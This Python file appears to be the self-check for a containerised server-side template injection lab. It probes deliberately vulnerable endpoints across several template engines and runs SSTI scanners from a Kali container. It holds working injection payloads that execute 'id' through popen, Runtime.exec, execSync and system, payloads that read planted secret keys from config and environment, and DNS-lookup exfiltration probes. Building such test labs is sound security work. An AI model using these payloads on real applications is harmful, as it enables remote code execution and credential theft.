"""Self-check of the template engines lab (run it with ./check.sh).

Each row of the template_injection design that has a page is sent with fresh random factors and
compared with the answer the design states. The pages of the rce skill are in check_cli.py. In a payload, A*B is written out as two random numbers,
P is their product and Q is P+1. A row the lab contradicts is not bent to pass: its real answer is
asserted here, and the README says what it corrects.

Order matters: the default-path rows run first and must leave every process-start log empty; only
then come the lookups, the command rows and the scanners.
"""

from __future__ import annotations

import html
import json
import random
import re
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

import yaml

LAB = Path(__file__).resolve().parent
sys.dont_write_bytecode = True
sys.path.insert(0, str(LAB))            # check.sh starts Python isolated, which leaves the script's own folder out
import check_cli  # noqa: E402

PORTS = {"jinja": 9131, "php": 9132, "java": 9133, "node": 9134, "outsider": 9135, "cli": 9136}
KALI = "redamon-kali-sandbox:latest"
NETWORK = "template-engines-net"
DOMAIN = "oast.invalid"
failures: list[str] = []


def check(name: str, ok: bool, detail: str = "") -> bool:
    print(f"{'PASS' if ok else 'FAIL'}  {name}" + ("" if ok or not detail else f"\n        {detail}"))
    if not ok:
        failures.append(name)
    return ok


def docker(*args: str) -> str:
    return subprocess.run(["docker", *args], capture_output=True, text=True, check=True).stdout


def log(container: str, kind: str) -> list[dict]:
    lines = docker("exec", f"template-engines-{container}", "labctl", kind).splitlines()
    return [json.loads(line) for line in lines]


def starts() -> dict[str, int]:
    return {name: len(log(name, "exec")) for name in PORTS}


def reset() -> None:
    for name in PORTS:
        docker("exec", f"template-engines-{name}", "labctl", "reset")


def send(container: str, target: str, value: str | None = None) -> tuple[int, str]:
    """`target` is "/path?field", "POST /path field" (JSON), "FORM /path field" or "HEADER /path Name"."""
    base = f"http://127.0.0.1:{PORTS[container]}"
    headers, data = {}, None
    if target.startswith("/"):
        path, _, field = target.partition("?")
        url = base + path + (f"?{urllib.parse.urlencode({field: value})}" if field else "")
    else:
        kind, path, field = target.split(" ")
        url = base + path
        if kind == "POST":
            data, headers = json.dumps({field: value}).encode(), {"Content-Type": "application/json"}
        elif kind == "FORM":
            data = urllib.parse.urlencode({field: value}).encode()
        else:
            headers = {field: value}
    try:
        with urllib.request.urlopen(urllib.request.Request(url, data, headers), timeout=20) as answer:
            return answer.status, html.unescape(answer.read().decode("utf-8", "replace"))
    except urllib.error.HTTPError as error:
        return error.code, html.unescape(error.read().decode("utf-8", "replace"))


class Factors:
    def __init__(self) -> None:
        self.a, self.b = random.randint(1001, 9999), random.randint(1001, 9999)
        self.p = self.a * self.b

    def fill(self, text: str) -> str:
        text = text.replace("A*B", f"{self.a}*{self.b}").replace("==P", f"=={self.p}").replace("==Q", f"=={self.p + 1}")
        return text.replace("<P>", str(self.p)).replace("<P,>", f"{self.p:,}")


# (what the row proves, container, target, payload, status, text the answer must hold or None)
# A text that starts with "!" must be absent.
Row = tuple[str, str, str, str, int, "str | None"]

SEARCH, NEWS, NOTE = "/search?q", "POST /api/newsletter/preview signature", "POST /api/notify/preview subject"
GREET, TERR, TBOX = "/twig/greet?name", "/twig/error?name", "/twig/sandbox?name"
FTL, FERR, VTL = "/freemarker/greet?name", "/freemarker/error?name", "/velocity?name"
SPEL, FILTER = "/spel/validate?code", "/spel/restricted?filter"
PRICE, VM, VMNULL, VMHOST, ESM, LODASH = ("POST /api/pricing/formula formula", "/vm/plain?expr", "/vm/null?expr",
                                          "/vm/host?expr", "/esm?expr", "/lodash?name")
VIEW, HEAD, TEXT = "/thymeleaf/view?lang", "HEADER /thymeleaf/header X-Lang", "/thymeleaf/text?name"
OUT = "this.constructor.constructor('return process.version')()"

DEFAULT_PATH: list[Row] = [
    # Jinja2
    ("jinja2 in band", "jinja", SEARCH, "{{A*B}}", 200, "<P>"),
    ("jinja2 error rung, sandbox", "jinja", NEWS, "{{ {}[A*B].x }}", 500, "dict object has no element <P>"),
    ("jinja2 success hides the text, sandbox", "jinja", NEWS, "{{A*B}}", 200, "!<P>"),
    ("jinja2 pair good, sandbox", "jinja", NEWS, "{{ 1/(A*B==P) }}", 200, "ready"),
    ("jinja2 pair bad, sandbox", "jinja", NEWS, "{{ 1/(A*B==Q) }}", 500, "ZeroDivisionError"),
    ("jinja2 fact through the error, sandbox", "jinja", NEWS, "{{ {}[joiner].x }}", 500, "jinja2.utils.Joiner"),
    ("jinja2 fact: joiner", "jinja", SEARCH, "{{ joiner }}", 200, "jinja2.utils.Joiner"),
    ("jinja2 fact: config names", "jinja", SEARCH, "{{ config|list }}", 200, "SECRET_KEY"),
    ("jinja2 fact: config count", "jinja", SEARCH, "{{ config|length }}", 200, "Results for: "),
    ("jinja2 named by hand", "jinja", SEARCH, "{{7*'7'}}", 200, "7777777"),
    ("jinja2 expression context", "jinja", "/context/expression?value", "A*B", 200, "Value: <P>"),
    ("jinja2 attribute context", "jinja", "/context/attribute?value", "name~A*B", 200, "Sam<P>"),
    ("jinja2 key context", "jinja", "/context/key?value", "']~A*B~d['", 200, "<P>"),
    ("jinja2 key context, error only", "jinja", "/context/key?value", "x'~A*B~''].zq~d['", 500, "x<P>"),
    ("jinja2 computed key proves nothing", "jinja", "/context/key?value", "x'~A*B~'", 200, "!<P>"),
    ("filter refuses {{", "jinja", "/filtered?q", "{{A*B}}", 403, "blocked"),
    ("filter: print statement", "jinja", "/filtered?q", "{% print(A*B) %}", 200, "<P>"),
    ("filter: shadowed variable", "jinja", "/filtered?q", "{% set title = A*B %}", 200, "<h1><P></h1>"),
    ("filter: boolean good", "jinja", "/filtered?q", "{% if 1/(A*B==P) %}{% endif %}", 200, None),
    ("filter: boolean bad", "jinja", "/filtered?q", "{% if 1/(A*B==Q) %}{% endif %}", 500, None),
    ("filter refuses _", "jinja", "/filtered/names?q", "{{ ''.__class__ }}", 403, "blocked"),
    ("filter: escaped underscores", "jinja", "/filtered/names?q", r"{{ ''|attr('\x5f\x5fclass\x5f\x5f') }}", 200, "<class 'str'>"),
    # Twig
    ("twig in band", "php", GREET, "{{A*B}}", 200, "<P>"),
    ("twig error rung", "php", TERR, '{{ include("x"~(A*B)) }}', 500, '"x<P>" is not defined'),
    ("twig pair good", "php", TERR, "{{ 1/(A*B==P) }}", 200, None),
    ("twig pair bad", "php", TERR, "{{ 1/(A*B==Q) }}", 500, "Division by zero"),
    ("twig fact: version", "php", GREET, r"{{ constant('Twig\\Environment::VERSION') }}", 200, "3.27.0"),
    ("twig fact: context names", "php", GREET, "{{ _context|keys|join(',') }}", 200, "user,title"),
    ("twig named by hand", "php", GREET, "{{7*'7'}}", 200, "Hello 49"),
    ("twig named by hand, 1/0 fails", "php", GREET, "{{ 1/(7*7==50) }}", 500, None),
    ("twig shadowed variable", "php", GREET, "{% set title = A*B %}", 200, "<P>"),
    ("twig sandbox keeps arithmetic", "php", TBOX, "{{A*B}}", 200, "<P>"),
    ("twig sandbox pair good", "php", TBOX, "{{ 1/(A*B==P) }}", 200, None),
    ("twig sandbox pair bad", "php", TBOX, "{{ 1/(A*B==Q) }}", 500, "Division by zero"),
    ("twig sandbox refuses the error rung", "php", TBOX, '{{ include("x"~(A*B)) }}', 500, "!x<P>"),
    ("twig sandbox refuses the version", "php", TBOX, r"{{ constant('Twig\\Environment::VERSION') }}", 500, "!3.27.0"),
    ("twig expression context", "php", "/twig/context/expression?name", "A*B", 200, "Value: <P>"),
    ("twig attribute context", "php", "/twig/context/attribute?name", "name~A*B", 200, "Sam<P>"),
    ("twig key context", "php", "/twig/context/key?name", "']~A*B~d['", 200, "<P>"),
    # FreeMarker
    ("freemarker in band", "java", FTL, "${(A*B)?c}", 200, "<P>"),
    ("freemarker prints separators", "java", FTL, "${A*B}", 200, "<P,>"),
    ("freemarker error rung", "java", FERR, '${("x"+(A*B)?c)?number}', 500, '"x<P>"'),
    ("freemarker pair good", "java", FERR, "${1/((A*B==P)?then(1,0))}", 200, None),
    ("freemarker pair bad", "java", FERR, "${1/((A*B==Q)?then(1,0))}", 500, "Arithmetic operation failed"),
    ("freemarker fact: version", "java", FTL, "${.version}", 200, "2.3.34"),
    ("freemarker fact: model names", "java", FTL, '${.data_model?keys?join(",")}', 200, "user"),
    ("freemarker #{ } form", "java", FTL, "#{A*B}", 200, "<P>"),
    ("freemarker [= ] is echoed by default", "java", FTL, "[=A*B]", 200, "!<P>"),
    ("freemarker named by hand", "java", FERR, "${7*'7'}", 500, "Expecting: number"),
    ("freemarker expression context", "java", "/freemarker/context/expression?name", "(A*B)?c", 200, "Value: <P>"),
    ("freemarker attribute context needs +", "java", "/freemarker/context/attribute?name", "name+(A*B)?c", 200, "Sam<P>"),
    ("freemarker key context needs + and a real key", "java", "/freemarker/context/key?name",
     "name']+(A*B)?c+d['name", 200, "Sam<P>Sam"),
    # Velocity
    ("velocity in band", "java", VTL, "#set($x=A*B)$x", 200, "<P>"),
    ("velocity error rung", "java", VTL, '#set($x=A*B)#include("x$x")', 500, "'x<P>'"),
    ("velocity pair good (false half)", "java", VTL, '#if(A*B==Q)#include("zqx")#end', 200, None),
    ("velocity pair bad (true half)", "java", VTL, '#if(A*B==P)#include("zqx")#end', 500, "zqx"),
    ("velocity echoes ${ }", "java", VTL, "${A*B}", 200, "!<P>"),
    # Smarty 4 and 5
    *[row for major, version in ((4, "4.5.5"), (5, "5.4.3")) for row in (
        (f"smarty {major} in band", "php", f"/smarty{major}?name", "{A*B}", 200, "<P>"),
        (f"smarty {major} error rung", "php", f"/smarty{major}?name", '{include file="x{A*B}"}', 500, "file:x<P>"),
        (f"smarty {major} pair good", "php", f"/smarty{major}?name", "{1/(A*B==P)}", 200, None),
        (f"smarty {major} pair bad", "php", f"/smarty{major}?name", "{1/(A*B==Q)}", 500, "Division by zero"),
        (f"smarty {major} fact: version", "php", f"/smarty{major}?name", "{$smarty.version}", 200, version))],
    # SpEL
    ("spel message ${ }", "java", SPEL, "${A*B}", 200, "Format '<P>'"),
    ("spel message #{ }", "java", SPEL, "#{A*B}", 200, "Format '<P>'"),
    ("spel error rung, index", "java", SPEL, "${{1}[A*B]}", 500, "<P,>"),
    ("spel error rung, valueOf", "java", SPEL, '${T(java.lang.Integer).valueOf("x"+A*B)}', 500, '"x<P>"'),
    ("spel pair good", "java", SPEL, "${1/((A*B==P)?1:0)}", 200, None),
    ("spel pair bad", "java", SPEL, "${1/((A*B==Q)?1:0)}", 500, "/ by zero"),
    ("spel fact: java version", "java", SPEL, "${T(java.lang.System).getProperty('java.version')}", 200, "Format '21."),
    ("spel restricted: arithmetic", "java", FILTER, "A*B", 200, "<P>"),
    ("spel restricted: index error", "java", FILTER, "{1}[A*B]", 500, "<P,>"),
    ("spel restricted: pair good", "java", FILTER, "1/((A*B==P)?1:0)", 200, None),
    ("spel restricted: pair bad", "java", FILTER, "1/((A*B==Q)?1:0)", 500, None),
    ("spel restricted: no types", "java", FILTER, "T(java.lang.System).getProperty('java.version')", 500, "EL1005E"),
    # Thymeleaf
    ("thymeleaf text", "java", TEXT, "[[${A*B}]]", 200, "<P>"),
    ("thymeleaf text pair good", "java", TEXT, "[[${1/((A*B==P)?1:0)}]]", 200, None),
    ("thymeleaf text pair bad", "java", TEXT, "[[${1/((A*B==Q)?1:0)}]]", 500, None),
    ("thymeleaf fact", "java", TEXT, "[[${#execInfo.templateMode}]]", 200, "HTML"),
    ("thymeleaf view name in a parameter is refused under Spring", "java", VIEW, "__${A*B}__ :: x", 500, "This is forbidden"),
    ("thymeleaf view name in a header evaluates", "java", HEAD, "__${A*B}__ :: x", 500, "Error resolving template [user/<P>]"),
    # JavaScript
    ("pricing in band", "node", PRICE, "A*B", 200, '"total":<P>'),
    ("pricing error rung", "node", PRICE, "''['x'][A*B]", 500, "reading '<P>'"),
    ("pricing pair good", "node", PRICE, "[''][0+!(A*B==P)].length", 200, None),
    ("pricing pair bad", "node", PRICE, "[''][0+!(A*B==Q)].length", 500, None),
    ("pricing hides text", "node", PRICE, "typeof(1)+2", 422, "!number2"),
    ("pricing version through the error", "node", PRICE, f"''['x'][{OUT}]", 500, "reading 'v24."),
    ("pricing version as a number", "node", PRICE, f"parseInt({OUT}.slice(1))", 200, '"total":24}'),
    ("pricing context names through the error", "node", PRICE, "''['x'][Object.keys(this).join()]", 500, "price,qty"),
    ("vm plain: javascript by type", "node", VM, "typeof(1)+2", 200, "number2"),
    ("vm plain: 1/0 does not fail", "node", VM, "1/0", 200, "Infinity"),
    ("vm plain: version", "node", VM, OUT, 200, "v24."),
    ("vm null: arithmetic", "node", VMNULL, "A*B", 200, "<P>"),
    ("vm null: blocked", "node", VMNULL, OUT, 500, "!v24."),
    ("vm host function: version", "node", VMHOST, "f.constructor('return process.version')()", 200, "v24."),
    ("vm host object: version", "node", VMHOST, "o.constructor.constructor('return process.version')()", 200, "v24."),
    ("vm host: exposed names", "node", VMHOST, "Object.keys(this).join()", 200, "f,o"),
    ("es module: version", "node", ESM, "process.version", 200, "v24."),
    ("es module: no mainModule", "node", ESM, "process.mainModule", 200, "undefined"),
    ("es module: environment count", "node", ESM, "Object.keys(process.env).length", 200, "Result: "),
    ("lodash in band", "node", LODASH, "<%= A*B %>", 200, "<P>"),
    ("lodash in band, ${ }", "node", LODASH, "${A*B}", 200, "<P>"),
    ("lodash error rung", "node", LODASH, "<%= ''['x'][A*B] %>", 500, "reading '<P>'"),
    ("lodash pair good", "node", LODASH, "<%= [''][0+!(A*B==P)].length %>", 200, None),
    ("lodash pair bad", "node", LODASH, "<%= [''][0+!(A*B==Q)].length %>", 500, None),
    ("lodash fact: version", "node", LODASH, "<%= process.version %>", 200, "v24."),
    ("lodash named by hand", "node", LODASH, "${7*'7'}", 200, "Hello 49"),
]

LOOK_ALIKES: list[Row] = [row for host in ("jinja", "node") for row in (
    (f"{host} /echo prints the text back", host, "/echo?name", "{{A*B}}", 200, "!<P>"),
    (f"{host} /flaky fails on the good half", host, "/flaky?name", "{{ 1/(A*B==P) }}", 500, None),
    (f"{host} /flaky fails on the bad half", host, "/flaky?name", "{{ 1/(A*B==Q) }}", 500, None),
    (f"{host} /flaky answers plain text", host, "/flaky?name", "Sam", 200, "Sam"),
    (f"{host} /calc multiplies", host, "/calc?expr", "A*B", 200, "<P>"),
    (f"{host} /calc has no types", host, "/calc?expr", "typeof(1)+2", 400, "!number2"),
    (f"{host} /calc has no properties", host, "/calc?expr", "''['x'][A*B]", 400, "!<P>"),
    (f"{host} /widget leaves the braces to a browser", host, "/widget?name", "{{A*B}}", 200, "!<P>"),
    (f"{host} /widget looks like Angular", host, "/widget?name", "Sam", 200, "ng-app"),
    (f"{host} /news has 49 and a product already", host, "/news?topic", "{{A*B}}", 200, "10587703"),
    (f"{host} /news ignores the field", host, "/news?topic", "{{A*B}}", 200, "!<P>"),
    (f"{host} /help names the outsider", host, "/help", "", 503, "http://template-engines-outsider:8080/"))]

# The study's engine-unknown pairs: (3*4/2) and ((7*8)/(2*4)) are valid, their halves are not.
GENERIC = [("{{%s}}", "jinja", SEARCH), ("{{%s}}", "php", GREET), ("{%s}", "php", "/smarty4?name"),
           ("{%s}", "php", "/smarty5?name"), ("${%s}", "java", FTL), ("${%s}", "java", SPEL),
           ("[[${%s}]]", "java", TEXT), ("%s", "node", VM), ("<%%=%s%%>", "node", LODASH)]

# Each lookup must ask for the computed name; none starts a process.
LOOKUPS = [
    ("twig", "php", GREET, "{{ {'A': 'twig'~(A*B)~'.DOMAIN'}|map('checkdnsrr')|join }}", "twig<P>"),
    ("twig sandbox refuses it", "php", TBOX, "{{ {'A': 'twig'~(A*B)~'.DOMAIN'}|map('checkdnsrr')|join }}", None),
    ("smarty 4", "php", "/smarty4?name", "{gethostbyname('smarty'|cat:A*B|cat:'.DOMAIN')}", "smarty<P>"),
    ("smarty 5 refuses it", "php", "/smarty5?name", "{gethostbyname('smarty'|cat:A*B|cat:'.DOMAIN')}", None),
    ("spel", "java", SPEL, '${T(java.net.InetAddress).getByName("spel"+(A*B)+".DOMAIN")}', "spel<P>"),
    ("node eval", "node", ESM, "process.getBuiltinModule('dns').lookup('js'+A*B+'.DOMAIN',()=>{})", "js<P>"),
    ("lodash", "node", LODASH, "<%= process.getBuiltinModule('dns').lookup('js'+A*B+'.DOMAIN',()=>{}) %>", "js<P>"),
    ("jinja2, after an escape", "jinja", SEARCH, "{{ cycler.__init__.__globals__.__builtins__.__import__('socket')"
     ".gethostbyname('jinja'~(A*B)~'.DOMAIN') }}", "jinja<P>"),
    ("vm, after an escape", "node", VM, "this.constructor.constructor(\"process.getBuiltinModule('dns')"
     ".lookup('vm'+A*B+'.DOMAIN',()=>{})\")()", "vm<P>"),
]

UID = "uid=10001(lab)"
# The last number is how many processes the row must start: that is the proof the trap works.
COMMANDS: list[tuple[str, str, str, str, int, "str | None", int]] = [
    ("jinja2", "jinja", SEARCH, "{{ cycler.__init__.__globals__.os.popen('id').read() }}", 200, UID, 1),
    ("jinja2 one bit, blind", "jinja", NOTE,
     "{{ 1/('uid=' in cycler.__init__.__globals__.os.popen('id').read()) }}", 200, None, 1),
    ("jinja2 sandbox refuses it", "jinja", NEWS, "{{ cycler.__init__.__globals__.os.popen('id').read() }}", 500, "SecurityError", 0),
    ("twig", "php", GREET, "{{ ['id']|filter('system')|join }}", 200, UID, 1),
    ("twig sandbox refuses it", "php", TBOX, "{{ ['id']|filter('system')|join }}", 500, None, 0),
    ("smarty 4", "php", "/smarty4?name", "{system('id')}", 200, UID, 1),
    ("smarty 5 refuses it", "php", "/smarty5?name", "{system('id')}", 500, None, 0),
    ("freemarker", "java", FTL, '${"freemarker.template.utility.Execute"?new()("id")}', 200, UID, 1),
    ("spel, the design's form: runs, output lost on JDK 21", "java", SPEL,
     '${new String(T(java.lang.Runtime).getRuntime().exec("id").getInputStream().readAllBytes())}', 500, "EL1029E", 1),
    ("spel, inputReader(): output shown", "java", SPEL,
     '${T(java.lang.Runtime).getRuntime().exec("id").inputReader().readLine()}', 200, UID, 1),
    ("spel restricted refuses it", "java", FILTER, 'T(java.lang.Runtime).getRuntime().exec("id")', 500, "EL1005E", 0),
    ("node eval", "node", ESM, "process.getBuiltinModule('child_process').execSync('id')", 200, UID, 1),
    ("lodash", "node", LODASH, "<%= process.getBuiltinModule('child_process').execSync('id') %>", 200, UID, 1),
    ("vm", "node", VM, "this.constructor.constructor(\"return process.getBuiltinModule('child_process')"
     ".execSync('id').toString()\")()", 200, UID, 1),
]

SSTIMAP = "sstimap --no-color -u 'http://template-engines-{host}:8080{path}' {body}-e {engine}"
GENERIC_ENGINE = "eval_generic -r REB"
NUCLEI = ("nuclei -duc -ni -nc -u 'http://template-engines-jinja:8080{path}' -dast "
          "-t /root/nuclei-templates/dast/vulnerabilities/ssti/reflection-ssti.yaml")
SQLMAP = "sqlmap --batch --ssti -u 'http://template-engines-jinja:8080{path}' -p {field}"


def sstimap(host: str, path: str, engine: str, field: str = "") -> str:
    body = (f"-m POST --data-type json -H 'Content-Type: application/json' -d '{{\"{field}\":\"*\"}}' " if field else "")
    return SSTIMAP.format(host=host, path=path, body=body, engine=engine)


# What a run that finished without a hit prints: a scanner that died also "found nothing".
FINISHED = {"sstimap": "appear to be not injectable", "nuclei": "No results found", "sqlmap": "SSTI scan complete"}

# (name, container, command, text of a hit, must it hit, requests and commands seen on 2026-12-29)
# Hits and "no command at all" are asserted; the counts are compared and a change is printed.
SCANS = [
    ("sstimap smarty on Smarty 4.5.5", "php", sstimap("php", "/smarty4?name=*", "smarty"), "Engine: Smarty", True, 14, 2),
    ("sstimap smarty on Smarty 5.4.3", "php", sstimap("php", "/smarty5?name=*", "smarty"), "Engine: Smarty", True, 14, 0),
    ("sstimap velocity on Velocity 2.4.1", "java", sstimap("java", "/velocity?name=*", "velocity"), "Engine: Velocity", True, 15, 2),
    ("sstimap eval_generic on Smarty 4.5.5", "php", sstimap("php", "/smarty4?name=*", GENERIC_ENGINE), "Engine: Eval_generic", True, 14, 0),
    ("sstimap eval_generic on Smarty 5.4.3", "php", sstimap("php", "/smarty5?name=*", GENERIC_ENGINE), "Engine: Eval_generic", True, 14, 0),
    ("sstimap eval_generic misses Velocity", "java", sstimap("java", "/velocity?name=*", GENERIC_ENGINE), "Engine: ", False, 77, 0),
    ("sstimap eval_generic on /search", "jinja", sstimap("jinja", "/search?q=*", GENERIC_ENGINE), "Engine: Eval_generic", True, 15, 0),
    ("sstimap eval_generic on the newsletter", "jinja", sstimap("jinja", "/api/newsletter/preview", GENERIC_ENGINE, "signature"), "Engine: Eval_generic", True, 32, 0),
    ("sstimap eval_generic on the notification", "jinja", sstimap("jinja", "/api/notify/preview", GENERIC_ENGINE, "subject"), "Engine: Eval_generic", True, 60, 0),
    ("sstimap eval_generic on /echo", "jinja", sstimap("jinja", "/echo?name=*", GENERIC_ENGINE), "Engine: ", False, 77, 0),
    ("sstimap eval_generic on /flaky", "jinja", sstimap("jinja", "/flaky?name=*", GENERIC_ENGINE), "Engine: ", False, 65, 0),
    ("sstimap jinja2 on /search", "jinja", sstimap("jinja", "/search?q=*", "jinja2"), "Engine: Jinja2", True, 14, 1),
    ("nuclei reflection-ssti on /search", "jinja", NUCLEI.format(path="/search?q=abc"), "[reflection-ssti]", True, 2, 0),
    ("nuclei reflection-ssti on /echo", "jinja", NUCLEI.format(path="/echo?name=abc"), "[reflection-ssti]", False, 14, 0),
    ("sqlmap --ssti on /search", "jinja", SQLMAP.format(path="/search?q=shoes", field="q"), "is vulnerable to SSTI", True, 99, 2),
    ("sqlmap --ssti on /echo", "jinja", SQLMAP.format(path="/echo?name=abc", field="name"), "is vulnerable to SSTI", False, 98, 0),
]


def holds(text: str | None, body: str) -> bool:
    if text is None:
        return True
    return text[1:] not in body if text.startswith("!") else text in body


def run_row(row: Row, rounds: int = 2) -> None:
    """Twice with new factors: a product that does not change with them proves nothing."""
    name, container, target, payload, status, text = row
    problem = ""
    for _ in range(rounds):
        factors = Factors()
        seen, body = send(container, target, factors.fill(payload))
        if seen != status or not holds(text and factors.fill(text), body):
            problem = f"{target} {factors.fill(payload)!r} -> {seen} {body[:300]!r}, wanted {status} {text and factors.fill(text)!r}"
            break
    check(name, not problem, problem)


def lab_safety() -> None:
    print("\n== The lab itself")
    for name in PORTS:
        config = json.loads(docker("inspect", f"template-engines-{name}"))[0]
        host = config["HostConfig"]
        ports = [binding["HostIp"] for bindings in (host["PortBindings"] or {}).values() for binding in bindings]
        check(f"{name}: unprivileged, no mount, loopback port, memory limit",
              not host["Privileged"] and not config["Mounts"] and ports == ["127.0.0.1"] and host["Memory"] > 0
              and config["Config"]["User"] == "10001:10001",
              f"privileged={host['Privileged']} mounts={config['Mounts']} ports={ports} memory={host['Memory']}")
        check(f"{name}: answers", send(name, "/")[0] == 200)


def scenario_pages() -> None:
    print("\n== The scenario pages, as a live run is graded")
    order = []
    for _ in range(2):
        factors = Factors()
        order += [send("jinja", NOTE, factors.fill(half))[0] for half in ("{{ 1/(A*B==P) }}", "{{ 1/(A*B==Q) }}")]
    order += [send("jinja", NOTE, value)[0] for value in
              ("{{ 1/('a'.join('bc')=='bac') }}", "{{ 1/('a'.join('bc')=='abc') }}")]
    check("notify answers pass, fail, pass, fail, then a second pair", order == [200, 500] * 3, str(order))
    seen = [hit["status"] for hit in log("jinja", "http") if hit["path"] == "/api/notify/preview"]
    check("the hit log shows the same order", seen == order, str(seen))
    check("notify shows nothing but the status", send("jinja", NOTE, Factors().fill("{{A*B}}"))[1].strip() == '{"status":"ok"}')
    factors = Factors()
    send("jinja", NEWS, factors.fill("{{ {}[A*B].x }}"))
    last = log("jinja", "http")[-1]
    check("the hit log holds the field value and the answer",
          last["fields"].get("signature") == factors.fill("{{ {}[A*B].x }}") and str(factors.p) in last["answer"], str(last))
    for container, page, action in (("jinja", "/newsletter", "/api/newsletter/preview"),
                                    ("jinja", "/notify", "/api/notify/preview"), ("node", "/pricing", "/api/pricing/formula")):
        check(f"{page} leads to {action}", action in send(container, page)[1])


def expected_results() -> None:
    print("\n== expected_results.yaml names what the lab has")
    document = yaml.safe_load((LAB / "expected_results.yaml").read_text(encoding="utf-8"))
    ports = {name.removeprefix("template-engines-"): host["port"] for name, host in document["hosts"].items()}
    check("the ports are this script's", ports == PORTS, str(ports))
    for name, scenario in document["scenarios"].items():
        target = scenario["target"]
        host, field = target["host"].removeprefix("template-engines-"), target["field"]
        call = f"{target['path']}?{field}" if target["method"] == "GET" else f"POST {target['path']} {field}"
        paths = [target["page"], *scenario["must_not_report"]]
        paths += [path for path in scenario["may_also_confirm"] if not path.startswith("/api/")]
        wanted = 500 if target["path"].endswith(".ashx") else 200          # "1" is no address of a web service
        check(f"{name}: its field and pages answer", send(host, call, "1")[0] == wanted
              and f"http://{target['host']}:8080{target['page']}" in scenario["prompt"]
              and all(status != 404 and "Not found" not in text for status, text in (send(host, path) for path in paths)), str(target))


def stored() -> None:
    print("\n== Stored render")
    factors, before = Factors(), re.search(r'value="([^"]*)"', send("jinja", "/profile")[1]).group(1)
    send("jinja", "FORM /profile display_name", factors.fill("{{A*B}}"))
    check("the card evaluates the stored name", str(factors.p) in send("jinja", "/card")[1])
    check("the profile page does not", str(factors.p) not in send("jinja", "/profile")[1])
    send("jinja", "FORM /profile display_name", before)
    check("the original value is back", f"Card of {before}" in send("jinja", "/card")[1])


def generic_pairs() -> None:
    print("\n== The study's engine-unknown syntax pairs")
    for shape, container, target in GENERIC:
        seen = [send(container, target, shape % text)[0] for text in ("(3*4/2)", "3*)2(/4", "((7*8)/(2*4))", "7)(*)8)(2/(*4")]
        check(f"{shape % '...'} on {target}", seen == [200, 500, 200, 500], str(seen))
    seen = [send("java", VTL, "${%s}" % text)[0] for text in ("(3*4/2)", "3*)2(/4", "((7*8)/(2*4))", "7)(*)8)(2/(*4")]
    check("${...} on Velocity shows nothing", seen == [200] * 4, str(seen))
    seen = [send("java", VTL, "#set($x=%s)$x" % text)[0] for text in ("(3*4/2)", "3*)2(/4", "((7*8)/(2*4))", "7)(*)8)(2/(*4")]
    check("#set on Velocity reacts to the first pair only", seen == [200, 500, 200, 200], str(seen))


def lookups() -> None:
    print("\n== Lookups, answered inside each container")
    for name in ("jinja", "php", "java", "node"):
        docker("exec", "-d", f"template-engines-{name}", "labctl", "dnssink", "60")
    time.sleep(1)
    for name, container, target, payload, label in LOOKUPS:
        factors, before = Factors(), len(log(container, "dns"))
        send(container, target, factors.fill(payload).replace("DOMAIN", DOMAIN))
        time.sleep(0.5)
        names = {entry["name"] for entry in log(container, "dns")[before:]}
        wanted = {f"{factors.fill(label)}.{DOMAIN}"} if label else set()
        check(f"lookup: {name}", names == wanted, f"{names} wanted {wanted}")


def commands() -> None:
    print("\n== Command rows: the trap must see each one")
    for name, container, target, payload, status, text, count in COMMANDS:
        before = len(log(container, "exec"))
        seen, body = send(container, target, payload)
        started = log(container, "exec")[before:]
        check(f"command: {name} ({count} started)", seen == status and holds(text, body) and len(started) == count,
              f"{seen} {body[:300]!r}, started {[entry['argv'] for entry in started]}")


def secrets() -> None:
    print("\n== Planted secrets (their values are never printed)")
    planted = dict(line.split("=", 1) for line in (LAB / "generated/secrets.env").read_text().split())
    check("jinja: SECRET_KEY is planted", planted["JINJA_SECRET_KEY"] in send("jinja", SEARCH, "{{ config['SECRET_KEY'] }}")[1])
    check("jinja: LAB_API_KEY is planted", planted["JINJA_API_KEY"] in send(
        "jinja", SEARCH, "{{ cycler.__init__.__globals__.os.environ['LAB_API_KEY'] }}")[1])
    check("node: LAB_API_KEY is planted", planted["NODE_API_KEY"] in send("node", ESM, "process.env.LAB_API_KEY")[1])
    check("java: LAB_API_KEY is planted", planted["JAVA_API_KEY"] in send(
        "java", SPEL, "${T(java.lang.System).getenv('LAB_API_KEY')}")[1])
    names = send("jinja", SEARCH, "{{ config|list }}")[1]
    check("a list of names shows no value", not any(value in names for value in planted.values()))


def kali(command: str) -> str:
    """The sandbox image may be mid-rebuild: exit code 125 is Docker's own failure to start it."""
    for attempt in range(20):
        run = subprocess.run(["docker", "run", "--rm", "--name", "template-engines-scan", "--memory", "1g",
                              "--network", NETWORK, "--entrypoint", "bash", KALI, "-c", command],
                             capture_output=True, text=True, timeout=600)
        if run.returncode != 125:
            return run.stdout + run.stderr
        print(f"      the Kali image does not start (attempt {attempt + 1}), waiting: {run.stderr.strip()[:160]}")
        time.sleep(30)
    raise SystemExit("the Kali image never started")


def scanners() -> None:
    print("\n== Scanners, from a throwaway Kali container on the lab's network")
    text = kali("for h in jinja php java node outsider cli; do curl -s -o /dev/null -w \"$h %{http_code}\\n\" http://template-engines-$h:8080/; done")
    check("every host answers by container name", text.split() == [
        word for name in ("jinja", "php", "java", "node", "outsider", "cli") for word in (name, "200")], text)
    reset()
    print(f"      {'scanner':<44}{'requests':>9}{'commands':>9}")
    for name, container, command, hit, wanted, requests, commands_seen in SCANS:
        docker("exec", f"template-engines-{container}", "labctl", "reset")
        output = kali(command)
        sent, started = len(log(container, "http")), log(container, "exec")
        note = "" if (sent, len(started)) == (requests, commands_seen) else f"   (was {requests} / {commands_seen})"
        print(f"      {name:<44}{sent:>9}{len(started):>9}{note}")
        finished = wanted or FINISHED[command.split()[0]] in output
        check(f"{name}: {'found' if wanted else 'nothing found'}, {'commands run' if commands_seen else 'no command'}",
              sent > 0 and finished and (hit in output) == wanted and bool(started) == bool(commands_seen),
              f"started {[entry['name'] for entry in started]}; {output[-600:]}")


def main() -> int:
    if not (LAB / "generated/secrets.env").exists():
        sys.exit("start the lab first: ./up.sh")
    reset()
    check("every process-start log starts empty", not any(starts().values()), str(starts()))
    lab_safety()
    docker("exec", "template-engines-outsider", "labctl", "reset")
    print("\n== The default path: every row of the design that has a page")
    for row in DEFAULT_PATH:
        run_row(row)
    scenario_pages()
    expected_results()
    print("\n== Look-alikes")
    for row in LOOK_ALIKES:
        run_row(row)
    stored()
    generic_pairs()
